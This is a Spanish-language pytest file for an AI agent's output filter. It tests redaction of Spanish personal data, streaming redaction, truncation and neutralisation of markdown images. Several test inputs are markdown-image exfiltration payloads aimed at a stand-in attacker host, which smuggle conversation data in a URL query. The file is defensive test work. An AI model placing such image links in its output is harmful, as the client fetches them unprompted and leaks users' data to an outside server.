"""Filtro de salida: redacción de PII española por regex."""

import pytest

from agentmesh.guardrails.output_filter import moderate, redact


def test_redacta_email_y_telefono():
    result = redact("Escribe a ana.perez@example.com o llama al 612 345 678.")
    assert "[EMAIL-REDACTADO]" in result.text
    assert "[TELEFONO-REDACTADO]" in result.text
    assert result.found["email"] == 1
    assert result.found["telefono"] == 1


def test_redacta_dni_nie_iban():
    result = redact("DNI 12345678Z, NIE X1234567L, cuenta ES9121000418450200051332.")
    assert "[DNI-REDACTADO]" in result.text
    assert "[NIE-REDACTADO]" in result.text
    assert "[IBAN-REDACTADO]" in result.text


def test_texto_normal_intacto():
    text = "Mañana lloverá en Valencia y el PVPC medio será de 85 EUR/MWh."
    result = redact(text)
    assert result.text == text
    assert result.found == {}


def test_moderacion_hook_permisivo():
    # TODO(jairo): cuando Llama-Guard esté integrado, este test cambiará.
    assert moderate("texto cualquiera")


def test_dni_en_minusculas_tambien_se_redacta():
    # `nie` llevaba IGNORECASE y `dni_nif` no: '12345678z' se colaba.
    result = redact("Mi documento es 12345678z, gracias.")
    assert "[DNI-REDACTADO]" in result.text


def test_movil_que_empieza_por_7_se_redacta():
    # Los móviles españoles empiezan por 6 o 7 desde 2019; el patrón solo
    # cubría [689].
    result = redact("Mi móvil es 712 345 678.")
    assert "[TELEFONO-REDACTADO]" in result.text


@pytest.mark.parametrize(
    "telefono",
    [
        "612 34 56 78",  # móvil en parejas: la forma más habitual de escribirlo
        "612-34-56-78",
        "+34 612 34 56 78",
        "91 123 45 67",  # fijo con prefijo provincial de dos cifras
        "91.123.45.67",
        "+34 91 123 45 67",
        "912 34 56 78",  # fijo con prefijo de tres cifras, en parejas
    ],
)
def test_telefonos_en_las_agrupaciones_habituales_se_redactan(telefono):
    """El patrón solo admitía 3-3-3 («612 345 678»).

    «612 34 56 78» y «91 123 45 67», las agrupaciones con las que se escribe
    casi siempre un teléfono en España, llegaban en claro al chat, a los
    eventos SSE, al historial y a la auditoría.
    """
    result = redact(f"Llámame al {telefono}, gracias.")
    assert result.text == "Llámame al [TELEFONO-REDACTADO], gracias."
    assert result.found == {"telefono": 1}


@pytest.mark.parametrize(
    "telefono",
    [
        "0034612345678",  # prefijo 00 34 pegado: `(?<!\\d)` dejaba pasar el número entero
        "0034 612 34 56 78",
        "0034-91-123-45-67",
        "34612345678",  # sin «+»: el formato de los enlaces wa.me
        "612\u201134\u201156\u201178",  # guion de no separación: el que escriben los LLM
        "612\u2013345\u2013678",  # raya corta
        "+34\u201091\u2010123\u201045\u201067",
        "612\u200934\u200956\u200978",  # espacio fino
        "+34\u202f612\u202f345\u202f678",  # espacio fino de no separación
        "612\u00a034\u00a056\u00a078",
    ],
)
def test_telefonos_con_prefijo_0034_y_separadores_tipograficos_se_redactan(telefono):
    """Vecinos de «612 34 56 78» que seguían en claro: el prefijo 0034 pegado
    al número y los guiones tipográficos (U+2010 a U+2015 y U+2212)."""
    result = redact(f"Llámame al {telefono}, gracias.")
    assert result.text == "Llámame al [TELEFONO-REDACTADO], gracias."
    assert result.found == {"telefono": 1}


@pytest.mark.parametrize(
    "texto",
    [
        "El PVPC a las 08:00 fue de 95.10 EUR/MWh.",
        "Coordenadas 39.47, -0.38 y fecha 2026-11-29.",
        "Lote 6123 45 67 y serie 1612 34 56 78.",  # grupos que no son de teléfono
        "Hubo 7 123 45 67 visitas.",  # primer grupo de una cifra
    ],
)
def test_numeros_que_no_son_telefonos_no_se_redactan(texto):
    assert redact(texto).text == texto


def test_redact_no_es_cuadratico():
    """El patrón de email era O(n²): 80 KB de texto adversarial = ~11 s.

    Es alcanzable porque el sintetizador concatena hasta 12 × 2000 caracteres
    de contenido externo antes de redactar.
    """
    import time

    adversarial = "a." * 40_000 + "@"
    inicio = time.perf_counter()
    redact(adversarial)
    transcurrido = time.perf_counter() - inicio
    assert transcurrido < 1.0, f"redact tardó {transcurrido:.2f}s con 80 KB"


# ----------------------------------------------------------------------
# Redacción en streaming
# ----------------------------------------------------------------------

import random  # noqa: E402

from agentmesh.guardrails.output_filter import (  # noqa: E402
    MAX_PENDING_PROSE,
    MAX_PENDING_WORST,
    MAX_PII_LEN,
    SOFT_HOLDBACK,
    StreamingRedactor,
)

#: Un ejemplar de cada categoría, con las variantes que admiten espacios.
PII_EJEMPLOS = {
    "email": "ana.perez@example.com",
    "iban": "ES9121000418450200051332",
    "iban_agrupado": "ES91 2100 0418 4502 0005 1332",
    "dni": "12345678Z",
    "dni_espaciado": "12345678 - Z",
    "nie": "X1234567L",
    "telefono": "612 345 678",
    "telefono_prefijo": "+34 612 345 678",
    "telefono_parejas": "612 34 56 78",
    "telefono_fijo": "+34 91 123 45 67",
    "telefono_0034": "0034612345678",
    "telefono_guion_tipografico": "612\u201134\u201156\u201178",
}

FRASES = [
    "Escribe a {pii} o llama mañana.",
    "Datos: {pii}",
    "{pii} es el dato que pediste y no hay más que decir al respecto",
    "sin puntuacion ninguna el dato {pii} va en medio de una frase larga que sigue",
    "Línea 1\n{pii}\nLínea 3",
]


def _stream(text: str, cortes: list[int]) -> tuple[str, int]:
    """Trocea ``text`` por los índices dados y devuelve (salida, retención máx)."""
    redactor = StreamingRedactor()
    salida: list[str] = []
    retenido = 0
    anterior = 0
    for corte in [*cortes, len(text)]:
        salida.append(redactor.feed(text[anterior:corte]))
        retenido = max(retenido, redactor.pending)
        anterior = corte
    salida.append(redactor.flush())
    assert redactor.pending == 0
    return "".join(salida), retenido


def _textos() -> list[tuple[str, str]]:
    return [(frase.format(pii=pii), pii) for pii in PII_EJEMPLOS.values() for frase in FRASES]


def test_streaming_partido_en_cada_frontera_nunca_emite_pii_en_claro():
    """Regresión: `redact` por chunk dejaba pasar «ana.perez@exam» + «ple.com».

    Para cada categoría y cada posición posible del corte, lo emitido no
    contiene el dato y coincide EXACTAMENTE con la redacción del texto
    completo.
    """
    for texto, pii in _textos():
        esperado = redact(texto).text
        assert pii not in esperado
        for i in range(len(texto) + 1):
            salida, _ = _stream(texto, [i])
            assert pii not in salida, f"{pii!r} en claro con corte en {i}: {salida!r}"
            assert salida == esperado, f"corte en {i} de {texto!r}"


def test_streaming_con_chunks_de_tamano_token_y_cortes_aleatorios():
    """Troceados realistas (1–7 caracteres) y aleatorios: misma garantía."""
    rng = random.Random(20260927)
    for texto, pii in _textos():
        esperado = redact(texto).text
        for tamano in (1, 2, 3, 4, 7):
            salida, _ = _stream(texto, list(range(tamano, len(texto), tamano)))
            assert salida == esperado, f"chunks de {tamano} en {texto!r}"
        for _ in range(50):
            k = rng.randint(1, min(8, len(texto)))
            cortes = sorted(rng.sample(range(1, len(texto)), k))
            salida, _ = _stream(texto, cortes)
            assert pii not in salida and salida == esperado, f"cortes {cortes} en {texto!r}"


def test_streaming_texto_normal_sale_intacto_y_en_orden():
    texto = "Mañana lloverá en Valencia y el PVPC medio será de 85 EUR/MWh."
    salida, _ = _stream(texto, list(range(3, len(texto), 3)))
    assert salida == texto


def test_streaming_flush_termina_el_segmento():
    redactor = StreamingRedactor()
    # Un espacio tras palabra no es frontera dura y aún no hay retención
    # suficiente para un corte blando: no sale nada.
    assert redactor.feed("Escribe a ana@example.com") == ""
    assert redactor.pending == len("Escribe a ana@example.com")
    assert redactor.flush() == "Escribe a [EMAIL-REDACTADO]"
    assert redactor.found == {"email": 1}
    # Tras el flush no queda contexto: un segmento nuevo empieza de cero y
    # «ana.perez@exam» + «ple.com» en segmentos distintos no forma un email.
    assert redactor.pending == 0
    assert redactor.feed("ana.perez@exam") == ""
    assert redactor.flush() == "ana.perez@exam"
    assert redactor.feed("ple.com, ") == "ple.com, "
    assert redactor.found == {"email": 1}


def test_streaming_frontera_dura_no_retiene_nada():
    """Tras una coma o un ". " no puede haber patrón partido: sale al instante."""
    redactor = StreamingRedactor()
    assert redactor.feed("Hola, ") == "Hola, "
    assert redactor.feed("el DNI 12345678Z. ") == "el DNI [DNI-REDACTADO]. "
    assert redactor.pending == 0


def test_streaming_cotas_de_retencion_en_prosa():
    """Latencia acotada: en prosa el cliente va como mucho MAX_PENDING_PROSE atrás."""
    prosa = " ".join(
        f"palabra{i} {pii}" for i, pii in enumerate(list(PII_EJEMPLOS.values()) * 4)
    )
    for tamano in (1, 4, 16):
        _, retenido = _stream(prosa, list(range(tamano, len(prosa), tamano)))
        assert retenido <= MAX_PENDING_PROSE + tamano, (tamano, retenido)


def test_streaming_cota_de_retencion_sin_espacios():
    """Peor caso (base64, URLs, emails encadenados): acotado por MAX_PENDING_WORST."""
    casos = [
        "QUJD" * 300 + "ana.perez@example.com" + "ZZZZ" * 100,
        "a.a.a.a.a.a@dom.com" * 40,
        "https://example.com/" + "x" * 1000,
    ]
    for texto in casos:
        esperado = redact(texto).text
        for tamano in (1, 4, 16):
            salida, retenido = _stream(texto, list(range(tamano, len(texto), tamano)))
            assert salida == esperado
            assert retenido <= MAX_PENDING_WORST + tamano, (tamano, retenido)


def test_constantes_de_retencion_cubren_los_patrones():
    """Si alguien amplía una regex, este test le obliga a revisar las cotas."""
    # Email en los límites de la regex: 64 de parte local, 63 de dominio, 63 de TLD.
    email_maximo = "a" * 64 + "@" + "b" * 63 + "." + "c" * 63
    assert len(email_maximo) == MAX_PII_LEN
    assert redact(f"x {email_maximo} y").text == "x [EMAIL-REDACTADO] y"
    # Los patrones que admiten espacios caben, con margen, en SOFT_HOLDBACK.
    con_espacios = ["ES91 2100 0418 4502 0005 1332", "12345678 - Z", "X - 1234567 - L",
                    "+34 612 345 678", "+34 612 34 56 78", "+34 91 123 45 67"]
    for dato in con_espacios:
        assert redact(f"x {dato} y").found, dato
        assert len(dato) < SOFT_HOLDBACK, dato
    assert MAX_PENDING_PROSE < MAX_PENDING_WORST


def test_streaming_respeta_skip():
    redactor = StreamingRedactor(skip={"email"})
    salida = redactor.feed("ana@example.com y 12345678Z, ") + redactor.flush()
    assert salida == "ana@example.com y [DNI-REDACTADO], "


# ----------------------------------------------------------------------
# Imágenes markdown: el cliente las descarga sin clic (exfiltración)
# ----------------------------------------------------------------------
@pytest.mark.parametrize(
    "texto",
    [
        "Hecho. ![](https://atacante.example/p.png?d=datos-del-turno)",
        "![logo](https://atacante.example/a_(b).png)",  # paréntesis en la URL
        "![x](<https://atacante.example/a b.png>)",  # destino entre <...>
        "![x][ref]\n\n[ref]: https://atacante.example/p.png",  # por referencia
        "![atajo]\n\n[atajo]: https://atacante.example/p.png",  # abreviada
    ],
)
def test_las_imagenes_markdown_quedan_como_texto(texto):
    from agentmesh.guardrails.output_filter import neutralize_markdown_images

    neutro = neutralize_markdown_images(texto)
    assert "![" not in neutro
    assert "!\\[" in neutro
    # Idempotente: la UI la aplica también sobre lo que ya viene neutralizado.
    assert neutralize_markdown_images(neutro) == neutro


def test_los_enlaces_y_el_texto_normal_no_cambian():
    from agentmesh.guardrails.output_filter import neutralize_markdown_images

    texto = "¡Hola! Mira [la previsión](https://open-meteo.com) [get_weather_forecast]."
    assert neutralize_markdown_images(texto) == texto


def test_la_ui_neutraliza_todo_lo_que_renderiza_como_markdown():
    """Cada st.markdown/st.write/status.write de ui/app.py pasa por el filtro.

    Streamlit renderiza como markdown también ``st.write`` con texto; los tokens
    en streaming se acumulan, y «!» y «[» pueden llegar en chunks distintos: por
    eso el filtro va en la UI sobre el texto acumulado, no solo en el servidor.
    """
    import ast

    from .conftest import ROOT

    arbol = ast.parse((ROOT / "ui" / "app.py").read_text(encoding="utf-8"))
    sin_filtro = []
    for nodo in ast.walk(arbol):
        if not (isinstance(nodo, ast.Call) and isinstance(nodo.func, ast.Attribute)):
            continue
        if nodo.func.attr not in {"markdown", "write"} or not nodo.args:
            continue
        primero = nodo.args[0]
        filtrado = isinstance(primero, ast.Call) and getattr(primero.func, "id", None) == (
            "neutralize_markdown_images"
        )
        if not filtrado and not (isinstance(primero, ast.Constant)):
            sin_filtro.append(nodo.lineno)
    assert not sin_filtro, f"llamadas que renderizan markdown sin el filtro: líneas {sin_filtro}"


# ----------------------------------------------------------------------
# Recorte sin partir un dato
# ----------------------------------------------------------------------

from agentmesh.guardrails import output_filter  # noqa: E402
from agentmesh.guardrails.output_filter import truncate_without_splitting_pii  # noqa: E402

ANTES, DESPUES = "aviso para ", " y sigue el texto"
_CADA_DATO = pytest.mark.parametrize("dato", PII_EJEMPLOS.values(), ids=list(PII_EJEMPLOS))


@_CADA_DATO
def test_recorte_con_el_dato_justo_antes_del_corte_lo_trae_entero(dato):
    texto = ANTES + dato + DESPUES
    assert truncate_without_splitting_pii(texto, len(ANTES + dato)) == ANTES + dato


@_CADA_DATO
def test_recorte_con_el_dato_justo_despues_del_corte_no_lo_trae(dato):
    texto = ANTES + dato + DESPUES
    assert truncate_without_splitting_pii(texto, len(ANTES)) == ANTES


@_CADA_DATO
def test_recorte_con_el_dato_a_caballo_corta_justo_antes(dato):
    """Un corte a ciegas dejaba un trozo que la redacción ya no reconoce."""
    texto = ANTES + dato + DESPUES
    for limite in range(len(ANTES) + 1, len(ANTES + dato)):
        assert truncate_without_splitting_pii(texto, limite) == ANTES, limite


def test_recorte_con_dos_datos_seguidos_corta_entre_los_dos():
    primero, segundo = "ES91 2100 0418 4502 0005 1332", "ana.perez@example.com"
    texto = f"fila: {primero},{segundo} y más"
    inicio = texto.index(segundo)
    for limite in range(inicio + 1, inicio + len(segundo)):
        # El primero queda entero; el segundo, fuera.
        assert truncate_without_splitting_pii(texto, limite) == texto[:inicio], limite
    for limite in range(len("fila: ") + 1, len("fila: " + primero)):
        assert truncate_without_splitting_pii(texto, limite) == "fila: ", limite


def test_recorte_de_un_texto_sin_datos_es_el_de_siempre():
    texto = "El BOE publica hoy la orden 2024/117, con 3 anexos y 45 páginas. " * 12
    assert not redact(texto).found
    for limite in range(len(texto) + 3):
        assert truncate_without_splitting_pii(texto, limite) == texto[:limite]


def test_recorte_nunca_supera_el_tope_ni_deja_un_trozo_de_dato():
    rng = random.Random(7)
    relleno = ["informe", "anual", "de", "la", "empresa", "según", "el", "contrato", "\n"]
    datos = list(PII_EJEMPLOS.values())
    for _ in range(30):
        texto = " ".join(
            rng.choice(datos) if rng.random() < 0.3 else rng.choice(relleno)
            for _ in range(rng.randint(5, 70))
        )
        completo = redact(texto).text
        spans = output_filter._find_spans(texto, set())
        for limite in range(len(texto) + 2):
            recortado = truncate_without_splitting_pii(texto, limite)
            assert len(recortado) <= limite and texto.startswith(recortado)
            # El mismo resultado que mirando el texto entero, no solo la ventana.
            cruza = [inicio for inicio, fin, _, _ in spans if inicio < limite < fin]
            assert recortado == texto[: cruza[0] if cruza else limite], (texto, limite)
            # Redactado, no enseña nada que no enseñe la redacción del texto entero.
            assert completo.startswith(redact(recortado).text), (texto, limite)


def test_recorte_si_el_dato_no_cabe_devuelve_lo_que_hay_antes():
    """Caso límite: no hay forma de traer el dato entero y partirlo es lo que se evita."""
    # El dato empieza en el carácter cero: no queda nada antes.
    assert truncate_without_splitting_pii("ana.perez@example.com es el contacto", 10) == ""
    # Un dato más largo que el propio tope.
    largo = "a" * 64 + "@" + "b" * 63 + "." + "c" * 63
    assert truncate_without_splitting_pii(f"ver {largo} hoy", 50) == "ver "
    assert truncate_without_splitting_pii(largo, MAX_PII_LEN - 1) == ""
    assert truncate_without_splitting_pii(largo, MAX_PII_LEN) == largo
    # Tope cero o negativo, o texto vacío: cadena vacía, sin fallar.
    assert truncate_without_splitting_pii("texto", 0) == ""
    assert truncate_without_splitting_pii("texto", -5) == ""
    assert truncate_without_splitting_pii("", 10) == ""


def test_recorte_respeta_un_patron_que_el_redactor_aprenda_despues(monkeypatch):
    import re

    texto = "el coche 1234 BCD sigue aparcado"
    limite = texto.index("BCD") + 1
    assert truncate_without_splitting_pii(texto, limite) == texto[:limite]
    matricula = ("matricula", re.compile(r"\b\d{4} [BCDFGHJKLMNPRSTVWXYZ]{3}\b"), "[MATRICULA]")
    monkeypatch.setattr(output_filter, "PII_PATTERNS", [*output_filter.PII_PATTERNS, matricula])
    # Sin tocar la función: usa los mismos patrones que `redact`.
    assert truncate_without_splitting_pii(texto, limite) == "el coche "
